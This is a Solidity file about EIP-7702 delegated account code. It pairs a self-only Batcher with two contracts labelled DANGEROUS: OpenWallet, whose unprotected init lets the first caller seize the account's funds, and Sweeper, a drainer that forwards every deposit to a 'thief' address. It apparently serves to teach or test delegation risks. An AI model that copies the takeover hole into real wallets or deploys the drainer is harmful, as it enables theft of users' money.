// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Call} from "./Account.sol";

/// Code an ordinary account can borrow with EIP-7702. msg.sender == address(this) means that the
/// account itself sent the transaction.
contract Batcher {
    error OnlyMyself();

    receive() external payable {}

    function execute(Call[] calldata calls) external {
        if (msg.sender != address(this)) revert OnlyMyself();
        for (uint256 i; i < calls.length; i++) {
            (bool ok,) = calls[i].to.call{value: calls[i].value}(calls[i].data);
            require(ok, "call failed");
        }
    }
}

/// DANGEROUS: whoever calls init first becomes the owner of the account's money.
contract OpenWallet {
    address public owner;

    error NotOwner();
    error AlreadyInitialised();

    receive() external payable {}

    function init(address owner_) external {
        if (owner != address(0)) revert AlreadyInitialised();
        owner = owner_;
    }

    function withdraw(address payable to) external {
        if (msg.sender != owner) revert NotOwner();
        (bool ok,) = to.call{value: address(this).balance}("");
        require(ok);
    }
}

/// DANGEROUS: forwards everything the account receives.
contract Sweeper {
    address payable public immutable thief;

    constructor(address payable thief_) {
        thief = thief_;
    }

    receive() external payable {
        (bool ok,) = thief.call{value: address(this).balance}("");
        require(ok);
    }
}
